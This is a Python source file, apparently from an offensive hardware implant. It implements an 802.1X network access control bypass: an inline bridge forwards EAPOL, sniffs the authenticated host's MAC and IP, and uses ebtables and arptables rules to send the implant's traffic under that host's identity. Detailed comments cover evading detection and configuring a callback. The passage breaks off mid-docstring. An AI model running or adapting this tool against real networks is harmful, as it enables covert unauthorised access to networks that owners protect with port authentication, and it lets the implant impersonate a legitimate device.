#!/usr/bin/env python3
"""
802.1X NAC bypass for the Raccoon Implant.

Technique (inline transparent bridge):
  [Switch] ←eth0— [Raccoon Pi] —eth1→ [Authenticated Device]

Phase 1 — Passive: bridge forwards all traffic including EAPOL (0x888E)
          so the downstream device stays authenticated.
Phase 2 — Discovery: one frame of the downstream device's own traffic
          names its MAC and its IPv4 address. The gateway is *not* read
          from the wire: a capture cannot determine the host's netmask,
          so every test for "which MAC forwards" is defeatable, and the
          router comes from DHCP option 3 instead.
Phase 3 — Active: six rules so the implant originates its own traffic
          under the victim's MAC -- `ebtables snat` outbound,
          `arptables mangle` for ARP, and two `ebtables dnat` inbound
          keyed on the implant's **own** address, which DHCP gives it.
          The bridge keeps its own MAC, so the victim's real traffic is
          forwarded untouched: measured, 0% packet loss for both, with
          the router holding one MAC for two addresses. Putting the
          victim's MAC on the bridge instead -- which this did for
          thirty commits -- made the kernel deliver the host's frames
          up the local stack and took the host off the network
          entirely, at 100% packet loss.

Based on:
  - https://github.com/scipag/nac_bypass
  - https://github.com/p292/NACKered
"""

import logging
import re
import shlex
import subprocess
import threading
import time
from typing import Optional

logger = logging.getLogger("raccoon.nac")

# How long the sequence waits for the host's own 802.1X exchange after
# EAPOL forwarding goes in. **A constant because the deadline's
# arithmetic adds it**: `_SEQUENCE_DEADLINE` must cover
# `_NAC_AUTH_PAUSE` + the two capture caps + `_NAC_DHCP_TIMEOUT`, and
# the test that computes that sum wrote this `10` out as a literal of
# its own -- so changing `time.sleep(10)` to 60 made the real forward
# path 240 s, equal to the deadline, with the suite still asserting
# 190. The mutation survived.
_NAC_AUTH_PAUSE = 10

# How often `reconcile` asks the kernel whether this rung is still what
# it installed, in seconds.
#
# **Ten, because every drift it repairs is a black hole while it
# lasts.** An address the bridge takes without an inbound pair has
# 100% packet loss and its frames go to the authenticated host's NIC;
# a bridge whose MAC changed under the rules leaves this implant with
# no way out at all. Each pass is six cheap reads -- one sysfs file,
# `ip -4 -o addr show`, `ip route show default` twice and three chain
# listings -- so a tick costs about what the watchdog's own does.
_NAC_RECONCILE_EVERY = 10

# Longer than dhclient's own 60 s give-up, so that the client's answer
# is what ends this and the deadline is only the backstop; and shorter
# than rung 4's own 240 s watch, so a wedged client is killed before the
# poller gives up on the sequence.
_NAC_DHCP_TIMEOUT = 90

# This sequence's own DHCP client files. Both of the files dhclient keeps
# -- the pid and the leases -- are per-invocation state, and both of this
# project's clients used the defaults: so they shared
# `/var/run/dhclient.pid`, and `dhclient -r` ends whatever that names,
# which made the teardown here kill the *radio rung's* client and leave
# this one renewing a lease taken under the host's identity. `/run` is
# tmpfs on the images this ships on, so neither file survives a reboot;
# the default lease file is mode 0644 under `/var/lib/dhcp` and names
# the address this implant took as the host, its gateway and its
# resolver.
#
# **And the lease file is read again while the rung is up**, because
# the client keeps renewing into it: see `reconcile`.
_NAC_DHCP_PID = "/run/raccoon-nac.pid"
_NAC_DHCP_LEASE = "/run/raccoon-nac.leases"
# The status flags `ip route show` prints and `ip route replace` refuses.
# `linkdown` is the one that matters -- every route whose output device
# has no carrier carries it, which is the bridge's state through most of
# this sequence -- and the others are its siblings in iproute2's own
# printer, dropped for the same reason rather than waiting to be
# discovered one at a time in the field.
_ROUTE_STATUS_TOKENS = ("linkdown", "dead", "offload", "trap",
                        "offload_failed", "rt_offload", "rt_trap")
# `ip route`'s route types, which come *before* the destination:
# `unreachable default` is a default route. Taken from iproute2's
# `rtnl_rtntype_a2n`.
_ROUTE_TYPES = ("unicast", "local", "broadcast", "anycast", "multicast",
                "throw", "unreachable", "prohibit", "blackhole", "nat",
                "xresolve", "none")


def _lease_fields(path: str):
    """`(address, prefix, router)` from a dhclient lease file.

    A copy of `beacon.py`'s `_radio_lease`, held against it by a test,
    for the reason that file states about every copy in this project:
    `beacon.py` is served as source to drop-box builds and may not
    import from the repository, and this module may not import *it*
    either -- that would pull the whole beacon into a component that
    needs fifteen lines.

    It is needed because the client runs with `-sf /bin/true`: dhclient's
    own script installs the address, and it answers a **release** with
    `ip -4 addr flush dev <iface>`, which would take every address on the
    bridge -- including the one an operator manages this implant on --
    and nothing can put that back. So the lease is read and the address
    installed by hand, exactly as the radio rung does it.

    Per `lease {` block, which is the other reader's rule and the reason
    it has one: the newest `fixed-address` with the newest subnet mask
    found anywhere in the file is an address paired with the mask of a
    network it was never on.
    """
    try:
        with open(path, "r") as handle:
            text = handle.read()
    except OSError:
        return "", 24, ""
    address = router = ""
    prefix = 24
    for line in text.splitlines():
        line = line.strip().rstrip(";")
        if line.startswith("lease ") or line == "lease":
            address = router = ""
            prefix = 24
        elif line.startswith("fixed-address "):
            address = line.split(None, 1)[1].strip()
        elif line.startswith("option routers "):
            router = line.split(None, 2)[2].strip().split(",")[0].strip()
        elif line.startswith("option subnet-mask "):
            mask = line.split(None, 2)[2].strip()
            try:
                bits = sum(bin(int(part)).count("1")
                           for part in mask.split("."))
            except ValueError:
                continue
            if 0 < bits <= 32:
                prefix = bits
    # Each field refused on its own, which is the other reader's rule:
    # a lease with a good router and a nonsense address answers with the
    # router and no address, and the caller treats "no address" as the
    # failure it is. Checked against ASCII digits rather than
    # `str.isdigit`, which answers True for Unicode digits -- so a
    # fullwidth "１２７" would otherwise reach `ip addr replace` as
    # something nobody typed.
    if not _is_ipv4(address):
        address = ""
    if not _is_ipv4(router):
        router = ""
    return address, prefix, router


def _is_group_mac(mac: str) -> bool:
    """Whether `mac` has the group bit set, so nobody's unicast address.

    **A next hop is never a group address**, and
    `_discover_from_a_syn`'s guard refused only the broadcast address,
    this implant and the sender. Measured through the real reader:
    `02:aa:bb:cc:dd:01 > 33:33:00:00:00:16` and `> 01:00:5e:00:00:fb`
    both came back as the host's next hop.

    **Reachable only by forging, and an earlier version of this
    paragraph said otherwise.** It claimed libpcap computes `tcp[13]`
    from a fixed offset, so that an 802.1Q tag would shift every header
    and let non-TCP frames through on a trunk port. Measured, twelve
    frames on a veth against the shipped filter -- three tagged IPv4
    SYNs, three untagged, three IPv6 SYNs, three tagged neighbour
    solicitations: **six matched, the tagged and untagged IPv4 SYNs,
    and nothing else.** Linux hands libpcap the de-tagged frame and
    tcpdump re-prints the tag, so the offsets are intact; the compiled
    program checks `0x800` and has no test for `0x86dd` or `0x8100` at
    all.

    The guard stays, because a forged frame can still carry a group
    destination and this costs one comparison. What is corrected is the
    reason: it is not a shape the wire produces on its own.

    What it cost: the ARP arm then accepts no other source as the
    gateway, no ARP frame has a multicast sender, so the static pair is
    silently dropped and `configure_network` falls to DHCP -- which
    takes a **second** address under the host's MAC on an 802.1X port
    rather than sharing the one it already has.
    """
    first = (mac or "").split(":")[0]
    try:
        return bool(int(first, 16) & 1)
    except ValueError:
        return False


def _is_ipv4(value: str) -> bool:
    """Whether `value` is a dotted-quad address and nothing else."""
    parts = (value or "").split(".")
    if len(parts) != 4:
        return False
    for part in parts:
        if not part or len(part) > 3:
            return False
        if any(character not in "0123456789" for character in part):
            return False
        if int(part) > 255:
            return False
    return True


def _run(cmd: str, check: bool = True,
         timeout: Optional[int] = None) -> subprocess.CompletedProcess:
    logger.debug("exec: %s", cmd)
    return subprocess.run(
        shlex.split(cmd),
        capture_output=True,
        text=True,
        check=check,
        timeout=timeout,
    )


def _sysctl_value(name: str) -> Optional[str]:
    """One sysctl's current value, or None if it cannot be read.

    So that a setting this sequence raises is put back to what it was
    rather than to the kernel's default: an operator who had already
    turned it on is not asking for it to be turned off by a teardown.
    """
    try:
        done = _run("sysctl -n %s" % name, check=False)
    except Exception as exc:                        # pragma: no cover
        logger.debug("%s could not be read: %s", name, exc)
        return None
    value = (done.stdout or "").strip()
    return value if done.returncode == 0 and value else None


def _pid_file_names_a_client(path: str) -> bool:
    """Whether `path` holds the pid of a running dhclient.

    **Because `dhclient -r -pf <file>` ends whatever that file names.**
    The private pid file was introduced so that this rung's release
    could not end the radio rung's client, which the shared default did
    -- and a file left behind by a client the kernel killed, plus pid
    reuse, re-opens it against any process at all. Measured on a real
    kernel: a `-pf` naming an unrelated `sleep` was killed, and the
    release exited 0.

    A missing file is False: there is nothing to release. An unreadable
    `/proc` entry is False as well, which is the conservative direction
    -- a lease left to expire costs an address in a pool, and killing
    the wrong process costs whatever that process was doing.
    """
    try:
        with open(path, "r") as handle:
            pid = int((handle.read() or "").split()[0])
    except (OSError, ValueError, IndexError) as exc:
        logger.debug("%s names no pid: %s", path, exc)
        return False
    try:
        with open("/proc/%d/cmdline" % pid, "rb") as handle:
            argv = handle.read().decode("utf-8", "replace")
    except OSError as exc:
        logger.debug("pid %d is not running: %s", pid, exc)
        return False
    return "dhclient" in argv.split("\x00")[0].rsplit("/", 1)[-1]


def _run_quiet(cmd: str, timeout: Optional[int] = None) -> bool:
    """One command, swallowing its exit status. Never raises.

    **Never raises for real now.** It caught `subprocess.TimeoutExpired`
    and nothing else, so a missing binary -- `ebtables`, `arptables`,
    `macchanger`; the project's own first-boot check does not look for
    all of them -- came out of here as `FileNotFoundError`, measured.
    Every sibling reader in this file wraps `_run` in `except
    Exception`, and the one called thirty times through the teardown did
    not: a raise between the rules coming out and `_go_live()` leaves
    this implant's own output dropped on the bridge and both member
    interfaces for good, which
    is the harm `_go_live()`'s position exists to prevent.

    `timeout` is for the one command here that waits on the network:
    `dhclient` in the foreground. Everything else answers at once, and
    this sequence runs on a thread of its own that `stop()` can only ask
    to finish -- a `subprocess.run` with no deadline cannot be
    interrupted at all, so a wedged client would leave the identity
    half-taken for ever. The radio rung has the same deadline for the
    same reason, and its page says so.
    """
    try:
        r = _run(cmd, check=False, timeout=timeout)
    except subprocess.TimeoutExpired:
        logger.error("%s did not finish within %ss and was killed",
                     cmd.split()[0], timeout)
        return False
    except (OSError, subprocess.SubprocessError) as exc:
        logger.error("%s could not be run: %s", cmd.split()[0], exc)
        return False
    return r.returncode == 0


def _ipv6_path(device: str) -> str:
    """Where the kernel keeps one device's `disable_ipv6`."""
    return "/proc/sys/net/ipv6/conf/%s/disable_ipv6" % device


def _ipv6_read(device: str):
    """`disable_ipv6` for one device, or None when it cannot be read.

    Through `/proc` and not `sysctl -w`, for the reason
    `_keep_addr_path` was written for before it: `sysctl` cannot
    address a device name with a dot in it, and `br0.100` is a real
    device on a bridge.
    """
    try:
        with open(_ipv6_path(device), "r") as handle:
            return handle.read().strip() or None
    except OSError as exc:
        logger.debug("%s could not be read: %s", _ipv6_path(device), exc)
        return None


def _ipv6_write(device: str, value: str) -> bool:
    """Set one device's `disable_ipv6`. Never raises."""
    try:
        with open(_ipv6_path(device), "w") as handle:
            handle.write(value)
        return True
    except OSError as exc:
        logger.debug("%s could not be written: %s", _ipv6_path(device), exc)
        return False


def _bridge_devices(bridge: str):
    """The bridge, and every device the kernel says hangs off it.

    `ip link set <bridge> down` deletes the routes through its **VLAN
    children** as well, because a child goes down with its parent.
    Measured: a route via `br0.100` is gone after the bounce, and a route
    via `br01` -- a different bridge whose name starts with the same
    three characters -- is still there. So the device test is the
    kernel's own statement of parentage, the `br0.100@br0` form in `ip -o
    link show`, and not a substring of the name: a tagged management
    network on the bridge is exactly the configuration this device meets,
    and a substring test would have kept the neighbouring bridge's routes
    instead of the children's.

    **A child of a child counts too**: `br0.100.200@br0.100` names its
    parent and not the bridge, and the whole stack goes down with the
    bridge. `ip -o link show` prints devices in ifindex order and a child
    is always created after its parent, so one pass over the list in
    order finds the stack.
    """
    found = [bridge]
    try:
        done = _run("ip -o link show", check=False)
    except Exception as exc:                        # pragma: no cover
        logger.debug("the device list could not be read: %s", exc)
        return found
    for line in (done.stdout or "").splitlines():
        parts = line.split(":")
        if len(parts) < 2:
            continue
        child, _, parent = parts[1].strip().partition("@")
        if parent in found and child and child not in found:
            found.append(child)
    return found


def _route_entries(text: str):
    """One spec per route, with a multipath route's legs joined onto it.

    `ip route show` prints a multipath route as a head line and one
    tab-indented `nexthop ...` line per leg, and neither half on its own
    is a spec `ip route replace` takes -- the head answers "No such
    device". Joined, they are: measured on iproute2 6.1, a route with
    one leg through the bridge and one elsewhere came back from
    `10.55.0.0/16 nexthop via ... dev br0 weight 1 nexthop via ... dev
    dummy0 weight 1` exactly as it was. So the legs are joined rather
    than the route being given up on, which is what this did first.
    """
    entries = []
    for line in text.splitlines():
        spec = line.strip()
        if not spec:
            continue
        if spec.startswith("nexthop ") and entries:
            entries[-1] = "%s %s" % (entries[-1], spec)
        else:
            entries.append(spec)
    return entries


def _route_destination(spec: str) -> str:
    """The destination `spec` is about, past any route type.

    `unreachable default` is a default route, and `ip route replace
    default via <gw> dev <bridge>` -- which `configure_network` runs --
    replaces it. Reading the first token only would have missed it, and
    an earlier form of this refused it as unreplayable: `ip route
    replace unreachable default` is accepted, measured.
    """
    parts = spec.split()
    if parts and parts[0] in _ROUTE_TYPES:
        parts = parts[1:]
    return parts[0] if parts else ""


def _route_through(spec: str, devices) -> bool:
    """Whether `spec` names one of `devices`, as a device and not as text.

    `" dev br0" in spec` is True of `dev br0.100` and of `dev br01`, and
    the three are three different devices: the first is destroyed by the
    bounce with the bridge, the second is too, and the **third is not**.
    Measured.
    """
    parts = spec.split()
    return any(parts[index + 1] in devices
               for index, token in enumerate(parts[:-1]) if token == "dev")


def _replayable_route(spec: str) -> str:
    """`spec` without the tokens `ip route show` prints and `replace` refuses.

    Measured on iproute2 6.1 against a real kernel, both of these
    answered the *whole* spec with an error, so the route was silently
    lost by a teardown whose log said it had been put back:

      * `linkdown`, printed for every route whose output device has no
        carrier -- which is the bridge's state for most of this sequence
        and all of a cold boot -- answers `either "to" is duplicate, or
        "linkdown" is a garbage`;
      * `expires 599sec`, printed for every route with a lifetime, which
        on a dual-stack segment is every RA-derived route, answers
        `argument "599sec" is wrong: "expires" value is invalid`.

    The status flags are dropped. `expires` keeps its number, because
    `expires 599` *is* taken -- so the route comes back with the
    lifetime it had left rather than as a permanent one. A route read in
    the last second of its lifetime prints `expires 0sec`, and `expires
    0` installs it with **no** lifetime at all -- measured -- so that
    one is put back with a second, which is what it had.
    """
    kept = []
    parts = spec.split()
    index = 0
    while index < len(parts):
        token = parts[index]
        if token in _ROUTE_STATUS_TOKENS:
            index += 1
            continue
        if (token == "expires" and index + 1 < len(parts)
                and parts[index + 1].endswith("sec")):
            seconds = parts[index + 1][:-3]
            kept.extend([token, "1" if seconds in ("", "0") else seconds])
            index += 2
            continue
        kept.append(token)
        index += 1
    return " ".join(kept)


def _displaced_routes(bridge: str):
    """Every route this sequence is about to destroy, as `ip route replace`
    takes it.

    Two readings, **neither of them filtered by device**, which is the
    third shape of this function and the first that works. Two different
    commands destroy routes here:

      * `ip route replace default` deletes the main table's default
        route silently -- whatever device it is on, so that one is kept
        even when the bridge is not in it;
      * `ip link set <bridge> down` deletes **every** route whose device
        is the bridge **or one of its children**, in **every** table and
        of either family. Measured: a `table 100` default through the
        bridge is gone after the bounce, so is a route through a VLAN
        interface on the bridge, and a `dev`-filtered read cannot see a
        multipath route at all.

    A `dev`-filtered read also does not print `dev`, because the device
    is the filter -- so the second form of this read the routes and
    could not replay one of them, and re-emitting the device by hand
    then produced two spellings of the same route. An unfiltered
    `table all` read prints the device on every line, so nothing has to
    be put back by hand and nothing is read twice.

    `proto kernel` entries are skipped: those are the connected routes
    the kernel re-adds by itself when the address comes back, including
    the local table's `local` and `broadcast` entries, which are all
    `proto kernel` -- measured, both families.

    Each entry is `(family_flag, spec)`, so the teardown can replay an
    IPv6 route with `ip -6`. The two families are read with `-4` and
    `-6` **explicitly**, because `ip route show table all` with no
    family dumps both and the flag could then only be guessed from the
    text. Never raises: a missing `ip` leaves the list empty, and an
    empty list restores nothing -- which is the state the device was in.
    """
    found = []
    devices = _bridge_devices(bridge)
    for flag, command in (("", "ip -4 route show table all"),
                          ("-6", "ip -6 route show table all")):
        try:
            done = _run(command, check=False)
        except Exception as exc:                    # pragma: no cover
            logger.debug("%s could not be read: %s", command, exc)
            continue
        for entry in _route_entries(done.stdout or ""):
            if "proto kernel" in entry:
                continue
            # The two things the sequence destroys, and nothing else: a
            # route through the bridge or one of its children, and the
            # main table's default route wherever it points.
            if not (_route_through(entry, devices)
                    or (_route_destination(entry) == "default"
                        and " table " not in entry)):
                continue
            spec = _replayable_route(entry)
            # **A route the teardown cannot put back must not be one it
            # claims to have kept.** A route through a nexthop *object*
            # prints as `nhid 5 via ... dev ...`, which `ip route
            # replace` answers "Nexthop specification and nexthop id are
            # mutually exclusive" to -- and the object itself does not
            # survive the bounce either, measured, so there is nothing
            # to point a restored route at. A spec with no device, no
            # gateway and no route type is a multipath head whose legs
            # did not reach this function.
            why = ""
            if " nhid " in " %s " % spec:
                why = ("it goes through an `ip nexthop` object, which the "
                       "bridge going down destroys as well")
            elif (" dev " not in spec and " via " not in spec
                    and len(spec.split()) == 1):
                why = ("it has no device, no gateway and no route type, so "
                       "it is a multipath head whose legs were not read "
                       "with it")
            if why:
                logger.warning(
                    "nac_bypass: %r is a route this teardown cannot put "
                    "back: %s. The bridge going down will delete it",
                    spec, why)
                continue
            found.append((flag, spec))
    return found


class NACBypass:
    """Manages an 802.1X NAC bypass on a transparent bridge."""

    def __init__(self, config: dict):
        net = config["network"]
        nac_cfg = config.get("nac_bypass", {})

        self.upstream = net["upstream_iface"]
        self.downstream = net["downstream_iface"]
        self.bridge = net["bridge_name"]

        self.victim_mac: Optional[str] = None
        self.victim_ip: Optional[str] = None
        # **No gateway fields.** The capture named one for seven
        # review rounds and was defeated seven times; the router comes
        # from DHCP option 3 now, and `_route_taken` is where it is
        # recorded. See `_discover_from_a_syn`.
        self.implant_mac: Optional[str] = None

        self.discovery_timeout = nac_cfg.get("discovery_timeout", 120)
        self.ssh_callback_ip = nac_cfg.get("ssh_callback_ip", "")
        self.ssh_callback_port = nac_cfg.get("ssh_callback_port", 22)
        self.nat_port_range = nac_cfg.get("nat_port_range", "61000-62000")

        self._running = False
        self._phase = "idle"
        # Whether this sequence ever began **installing** anything: set
        # where the first rule goes in, and never cleared, because it is
        # a historical fact about this object and not a state. The way
        # out's rung-4 deadline reads it to tell "the bridge was asked
        # for the host's address and refused" from "the sequence never
        # got that far", and neither `victim_mac` -- set two steps
        # earlier, at discovery -- nor `_phase` can answer that:
        # `stop()` ends at `_phase = "idle"`, the same phase as "never
        # started".
        self._rewrite_attempted = False
        # Whether this sequence ever really put its rules in, which is
        # when the switch first sees this implant's frames under the
        # host's MAC. Never cleared: `main.py`'s deadline writes the one
        # durable record from it, and `_phase` cannot answer afterwards
        # -- a refused start and a failed `configure_network` both end
        # at `"idle"` through `stop()`.
        self._rules_applied = False
        # The bridge's own MAC, read once the rules are about to go in:
        # the address the `ebtables snat` rules rewrite *from*.
        self._rewrite_from = None
        # One teardown at a time: see `stop`.
        self._teardown_lock = threading.Lock()
        # Raised by `stop()`, waited on by `_hold_the_rung`.
        self._stopped = threading.Event()
        # Each member port's `disable_ipv6` as this sequence found it.
        # See `apply_rewrite_rules`.
        self._ipv6_was = None
        # ── What the reconciler last saw, and what it changed ──
        #
        # Reported by `status`, which had none of it: measured, after
        # `watchdog.restart_bridge` deleted the bridge -- lease,
        # address and default route gone with it -- `status` still
        # answered `phase: active` with a router it no longer had a
        # route to. These fields are set by `reconcile` from the
        # kernel's own answers, so `status` reports a reading and not a
        # memory. See `reconcile`.
        self._covered = []            # addresses with an inbound pair
        self._uncovered = []          # addresses on the bridge without one
        self._rules_seen = 0          # of this rung's rules, in the chains
        self._chains_seen = {}        # ... and how many in each chain
        self._route_present = False   # was the default route there?
        self._rekeyed = 0             # times the bridge's MAC moved under them
        self._reconciled_at = None    # when the kernel was last asked
        self._drift = []              # what the last pass had to change
        # Chains the sweep could not read, so it cannot claim they are
        # clear. See `_own_rules_in_chains`.
        self._sweep_blind = []
        # What a teardown could not undo, as sentences for whoever
        # recovers the device. Declared here with its siblings rather
        # than created inside `stop()`, so a reader of this list sees
        # every field that answers for the device's state.
        self._teardown_left = []
        # And whether something is installed **now**, which is the
        # present-tense question a teardown has to ask. The two differ in
        # exactly the state that matters: the read-back refusal and the
        # `_running` check in `apply_rewrite_rules` both tear down and
        # leave the historical flag true, and a teardown keyed on *that*
        # took the bridge down, re-addressed it and brought it up with
        # nothing in the tables -- which is the downstream host's
        # forwarding, for three commands, for nothing.
        self._installed = False
        # What `configure_network` put on the bridge, so that `stop()`
        # can take exactly that off again. It is the *second half* of
        # taking the identity -- the first is the MAC -- and `stop()`
        # undid only the first: `ip link set <bridge> down` does not drop
        # an IPv4 address, so the host's own address, its default route
        # and a detached `dhclient` survived the teardown whose log line
        # says the bridge is transparent again.
        self._address_taken = None
        self._route_taken = None
        # **Every gateway this object has ever routed through**, and not
        # only the newest. `_route_taken` holds the newest one, which is
        # what `stop()` deletes -- but the "is this route mine?" filter
        # below needs the whole history: two climbs with different
        # gateways (a DHCP lease naming a different router, or a
        # re-discovered host on another segment) leave the *first*
        # climb's route in the table when its `del` was refused, and a
        # filter that only knows the newest adopts it as the operator's.
        # Appended in `configure_network`, dropped on a successful `del`
        # -- the same "only what really went away is forgotten" rule the
        # route ledger follows.
        self._routes_taken = []
        self._lease_taken = False
        # Every route this sequence destroys, as `ip` printed it, so
        # that `stop()` can put each back with the right family. See
        # `_displaced_routes`.
        self._route_displaced = []
        # And what `keep_addr_on_down` was on the bridge **and on each of
        # its children**, before the sequence raised it, so the teardown
        # leaves each operator's own setting rather than one default for
        # all of them.
        # Devices this rung set `keep_addr_on_down=1` on and whose
        # original value it could not read. Kept apart from the ledger
        # above because there is nothing to put back -- see
        # `apply_rewrite_rules` -- only something to name.
        # The same for `net.bridge.bridge-nf-call-iptables`, which the
        # teardown used to set to 0 whatever it had been.
        self._bridge_nf_was = None
        # And the address the bridge had before this sequence changed it,
        # read out of sysfs at the moment of the change. See `stop()`.

    # ── Phase 1: EAPOL forwarding ──

    def enable_eapol_forwarding(self):
        """Allow 802.1X EAPOL frames to traverse the bridge (normally dropped)."""
        logger.info("Phase 1 — enabling EAPOL forwarding on bridge %s", self.bridge)

        eapol_group = "01:80:c2:00:00:03"
        _run_quiet(f"ebtables -t filter -D FORWARD -d {eapol_group} -j DROP")

        # **Deleted before it is appended**, because the delete above
        # names a *different* rule: it removes a `-j DROP`, and this
        # appends a `-j ACCEPT`, so nothing ever took the ACCEPT out
        # again. This method runs at the first line of `_run_sequence`
        # and at the end of every `stop()`, and the way out's rung 4
        # re-runs the whole sequence at **every boot** of a device whose
        # identity it has taken -- so the rule set grew by at least two
        # ACCEPTs per boot, for ever, on the bridge's own forwarding
        # path. `ebtables -L` on a recovered device counted this
        # implant's reboots. A delete of a rule that is not there is a
        # non-zero exit and nothing else, which `_run_quiet` swallows.
        _run_quiet(f"ebtables -t filter -D FORWARD -d {eapol_group} -j ACCEPT")

        _run(
            f"ebtables -t filter -A FORWARD -d {eapol_group} -j ACCEPT",
            check=False,
        )

        # Allow all group addresses that 802.1X may use
        try:
            with open("/sys/class/net/{}/bridge/group_fwd_mask".format(self.bridge), "w") as f:
                f.write("8")  # bit 3 = 01:80:c2:00:00:03
        except (FileNotFoundError, PermissionError):
            _run_quiet(
                f"ip link set {self.bridge} type bridge group_fwd_mask 8"
            )

        logger.info("EAPOL forwarding enabled")
        self._phase = "eapol"

    # ── Phase 2: passive discovery ──

    def discover_hosts(self) -> bool:
        """Learn the downstream host's MAC and IPv4 address from its traffic.

        **Nothing about the gateway is learned here any more.** See
        `_discover_from_a_syn`: seven review rounds each found a
        topology that defeated the test deciding which MAC forwards,
        and the reason is structural -- this capture cannot determine
        the host's netmask. `configure_network` asks DHCP, which states
        the router and the mask authoritatively, and tears the sequence
        down if that fails.
        """
        logger.info("Phase 2 — discovering hosts (timeout %ds)", self.discovery_timeout)
        self._phase = "discovery"

        self.implant_mac = self._get_iface_mac(self.upstream)

        victim_mac, victim_ip = self._discover_from_a_syn()
        if not victim_mac:
            logger.error("Could not discover downstream device MAC")
            # **And say so in the phase.** `status` reported
            # `discovery` for the life of the process after this
            # returned False -- measured -- so an operator reading it
            # saw a sequence still looking for a host it had given up
            # on minutes earlier, which is `nac_bypass`'s own
            # documented common case and often *why* the port went
            # quiet.
            self._phase = "no-host"
            return False
        self.victim_mac = victim_mac
        logger.info("Victim MAC: %s", self.victim_mac)
        self.victim_ip = victim_ip
        logger.info("Victim IP: %s (the source address of its own traffic)",
                    self.victim_ip)

        self._phase = "discovered"
        return True

    def _get_iface_mac(self, iface: str) -> Optional[str]:
        r = _run(f"ip link show {iface}", check=False)
        m = re.search(r"link/ether ([0-9a-f:]{17})", r.stdout)
        return m.group(1) if m else None

    def _discover_downstream_mac(self) -> Optional[str]:
        """Capture first TCP SYN on the downstream interface to get the victim MAC."""
        victim, _address = self._discover_from_a_syn()
        return victim

    def _discover_from_a_syn(self) -> tuple:
        """`(victim_mac, victim_ip)` from one of the host's own SYNs.

        **Both from the same frame, and both authoritative.** `tcpdump
        -e` prints `src > dst` and then `<src-ip>.<port> >
        <dst-ip>.<port>`, so one line of the host's own traffic names
        the MAC it sends from and the IPv4 address it sends from. An IP
        packet's source address on this segment *is* the address the
        host uses here -- there is nothing to infer.

        **The gateway is not read here, and no longer anywhere.** This
        used to take the SYN's *destination* MAC as the next hop, and
        seven review rounds each found a topology that defeated the
        test which decided whether that MAC forwards: a positional ARP
        read, a derived `/0`, a SYN-ACK taken for the host's own SYN,
        no test that the frame had left the segment, "a public address
        means it left" (false wherever public IPv4 is routed on the
        access VLAN), "the last address that MAC claimed" (which proxy
        ARP forges), and finally the two proofs round 58 installed --
        "two or more distinct destinations" and "owns an address that
        is none of them". Both of those fall to an ordinary server with
        an IP alias: Linux's `inet_select_addr` picks the **primary**
        address for its ARP, so a file server reached on a secondary
        one states an address that is none of the destinations, and a
        host talking to two of its service addresses gives two
        destinations through one MAC. Measured end to end on a real
        bridge, the file server became the gateway and `ping` through
        it was 100% packet loss.

        The reason is structural: ARP and a SYN capture cannot
        determine the host's **netmask**, and without it "off-segment"
        is undecidable. So the route and the mask come from the DHCP
        server, which states them in options 3 and 1 -- the only
        authoritative answer available to a device on a wire. See
        `configure_network`.

        **And the address is not read from ARP.** `tell <x>` was taken
        as "the sender's own address by definition"; Linux's default
        `arp_announce = 0` is documented as "use any local address,
        configured on any interface", so it routinely carries an
        address from a different NIC and a different subnet --
        measured, `192.168.50.5` from a `dummy0` while the host's
        address on this segment was `10.20.3.57`.
        """
        r = _run(
            f"timeout {min(self.discovery_timeout, 30)} "
            f"tcpdump -Q in -i {self.downstream} -c 10 -e -nn "
            f"'tcp[13] & 18 == 2'",
            check=False,
        )
        output = (r.stdout or "") + (r.stderr or "")

        for line in output.splitlines():
            macs = [mac.lower() for mac in re.findall(
                r"([0-9a-f]{2}(?::[0-9a-f]{2}){5})", line, re.I)]
            if not macs:
                continue
            source = macs[0]
            if (source in ("ff:ff:ff:ff:ff:ff", self.implant_mac)
                    or _is_group_mac(source)):
                # A group **source** is nobody's frame: measured, a
                # line with `33:33:00:00:00:16` as the sender came back
                # with that address as the host.
                continue
            addresses = re.findall(
                r"(\d{1,3}(?:\.\d{1,3}){3})\.\d+ > "
                r"(\d{1,3}(?:\.\d{1,3}){3})\.\d+", line)
            if not addresses:
                # A line whose addresses could not be read names a MAC
                # and nothing to go with it. The next frame may.
                continue
            address = addresses[0][0]
            if not _is_ipv4(address) or address == "0.0.0.0":
                continue
            return source, address
        return None, None

    # ── Phase 3: active bypass ──

    def _silence_rules(self):
        """The OUTPUT drops, as `(command, spec)`, in install order.

        **The bridge is in this list, and for a round it was not.**
        The four rules named the two member ports only -- and a member
        port holds no address and no route, so nothing the implant
        *originates* leaves by one: the routing table picks the bridge.
        Measured on a real kernel in exactly the state between
        `_go_silent` and `_go_live`, with the bridge wearing the
        authenticated host's MAC: **0% packet loss**, all four counters
        at `pcnt=0`, and the capture on the switch-facing port holding
        an ARP request and an MLD report **sent under the host's MAC**.
        A second identity on an 802.1X port is this file's own
        definition of a NAC violation, produced during the one step
        whose guard exists to prevent it.

        The member ports stay, and the reason given for them was
        **wrong**: it said "a raw socket bound to one is not covered by
        the bridge's rule", and an `AF_PACKET` socket bypasses
        netfilter altogether, so the member-port rules do not cover
        that case either -- measured, two frames from a raw socket on
        the upstream port left the device with all three `iptables`
        OUTPUT counters at zero. Nothing in `iptables` can stop an
        `AF_PACKET` send; that is a residual of this window, named
        here rather than claimed away. What the member-port rules
        really cover is a socket bound to a member port *by address* --
        which an operator can create and this implant does not -- and
        they cost one comparison each.

        `ip6tables` is asked for **all three** devices, not the bridge
        alone: the leak the capture caught was half IPv6, and the
        member ports keep their own `fe80::` link-local address while
        enslaved -- measured, both of them -- so the kernel emits MLD
        and neighbour solicitations there too. A build with no
        `ip6tables` loses those rules and nothing else, because
        `_run_quiet` swallows it; that is named rather than assumed
        away.

        Every one of these is deleted by *spec* in `_go_live`, and a
        spec matches an operator's identical rule as readily as this
        implant's -- see there for why that is left as a residual rather
        than guarded by a flag.
        """
        rules = []
        for command in ("arptables", "iptables", "ip6tables"):
            for device in (self.upstream, self.downstream, self.bridge):
                rules.append((command, f"OUTPUT -o {device} -j DROP"))
        return rules

    def _go_silent(self):
        """Drop what this implant originates while the rules go in."""
        logger.info("Going silent — dropping all OUTPUT traffic")
        for command, spec in self._silence_rules():
            _run_quiet(f"{command} -A {spec}")

    def _go_live(self):
        """Remove the OUTPUT DROP rules to re-enable traffic.

        **Only what `_go_silent` put in.** `iptables -D` removes the
        *first* rule matching the spec, whoever added it -- so a
        teardown that had installed nothing took an operator's own `-A
        OUTPUT -o <iface> -j DROP` off the device. Measured. Reachable
        on every shutdown of a `nac_bypass`-enabled build whose
        discovery failed, which is this file's documented common case
        and is often *why* the port went quiet: `main.py` appends the
        component and `_stop_each` calls `stop()` regardless. This is
